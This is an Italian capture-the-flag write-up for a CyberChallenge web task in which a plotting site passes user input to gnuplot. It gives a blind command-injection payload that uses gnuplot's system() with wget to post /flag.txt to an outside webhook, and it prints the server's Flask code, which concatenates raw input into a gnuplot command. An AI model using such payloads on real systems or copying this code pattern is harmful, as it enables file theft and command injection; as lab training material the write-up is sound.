# Plotty Boy


Estrarre la chiave contenuta in ```/flag.txt```, dal sito https://plottyboy.challs.cyberchallenge.it. 

Inserendo una funzione matematica questo crea un'immagine. 
Bisogna individuare le informazioni riguardo il server da parte degli header. 
Browser diversi si comportano in modo diverso, e mostrano informazioni diverse. 
Per aprire gli strumenti di sviluppo, in base al browser si può fare tasto destro ed ispeziona o analizza, o F12. 

Da queste informazioni si scopre che il server utilizza gunicorn, un server per Python. È difficile fare una code injection in Python. 
Inoltre il file immagine generato si chiama ```pyGnuPlot_out.png ```, quindi utilizza la libreria PyGnuplot per generare l'immagine. 
Se si utilizza Chrome, questi header vengono scartati. Chrome scarta alcuni header che potrebbero essere vulnerabili. 

IL passaggio successivo è cercare come possono essere realizzati attacchi, ovvero cercando implementazioni o vulnerabilità. 
Alternativamente si può scegliere di testare direttamente la libreria. Non è efficiente, poiché cercando direttamente sul web è possibile arrivare alla stessa informazione più rapidamente. 

## Blind Command Injection
GNUplot stesso è un ambiente interattivo, come se fosse un linguaggio. Si cercano funzioni possibili per eseguire comandi. Esiste la funzione ```system```, quindi è possibile inserire comandi arbitrari da eseguire. 
Si può mandare il file con pingback:
```system("wget --post-file /flag.txt <your-webhook.site-URL>")```

GNUplot assume che l'input sia fidato, mentre in questo caso l'input non è fidato. È stato sviluppato pensando di essere eseguito da un utente sulla sua linea di comando. 

## Senza Blind Command Injection

Si può ottenere l'output senza effettuare un pingback. Essendo una libreria per realizzare disegni, sarà presenta un metodo per inserire del testo all'interno dell'immagine. Quindi si esegue la ```system``` per salvare in una variabile il valore della flag. In seguito si copia il valore di questa variabile nell'immagine. 
Si può riprodurre in locale per capire quale comando specifico da effettuare per ottenere il risultato. 


## Codice Sito Esfiltratos
Con un pingback si può estrarre il codice del sito:
```Python
from flask import Flask, render_template, request, abort
from flask import redirect, send_from_directory, url_for, send_file
from flask import make_response, send_file
import subprocess
import os
import io
import tempfile
import time

app = Flask(__name__)


def gnuplot_c(cmd):
    #
    # PyGnuplot is so great that I prefer to do this simple wrapper. \s
    # This ensure every connection has its instance of gnuplot. So
    # users can't interfere with each other
    #
    with open(os.devnull, 'wb') as devnull:
        proc = subprocess.Popen(['gnuplot', '-e', cmd], shell=False,
                                stdin=subprocess.PIPE,
                                stdout=devnull, stderr=devnull,
                                universal_newlines=True,)
        try:
            proc.wait(timeout=5)
        except subprocess.TimeoutExpired:
            proc.kill()


@app.route('/')
def index():
    return render_template('index.html')


@app.route('/render', methods=['POST'])
def plotrender():
    c = request.form.get('data', None)
    if c is None:
        abort(405)
    if '`' in c:
        return 'No hackerz pls'  # gnuplot......c'mon
    with tempfile.NamedTemporaryFile() as temp:
        cmd = 'set terminal png size 200,200; set output "{}";unset ytics;unset xtics;'.format(
            temp.name)
        cmd += "plot " + c + "; quit"
        gnuplot_c(cmd)
        tmp = io.BytesIO(temp.read())

    to_send = send_file(tmp, mimetype='image/png')
    # send file doesn't support setting a filename with an inline content-disposition,
    # so we manually set the header
    response = make_response(to_send)
    response.headers['Content-Disposition'] = 'inline; filename="pyGnuPlot_out.png"'
    response.headers['Cache-Control'] = 'no-cache, no-store, must-revalidate'
    return response


if __name__ == "__main__":
    app.run(debug=True)
```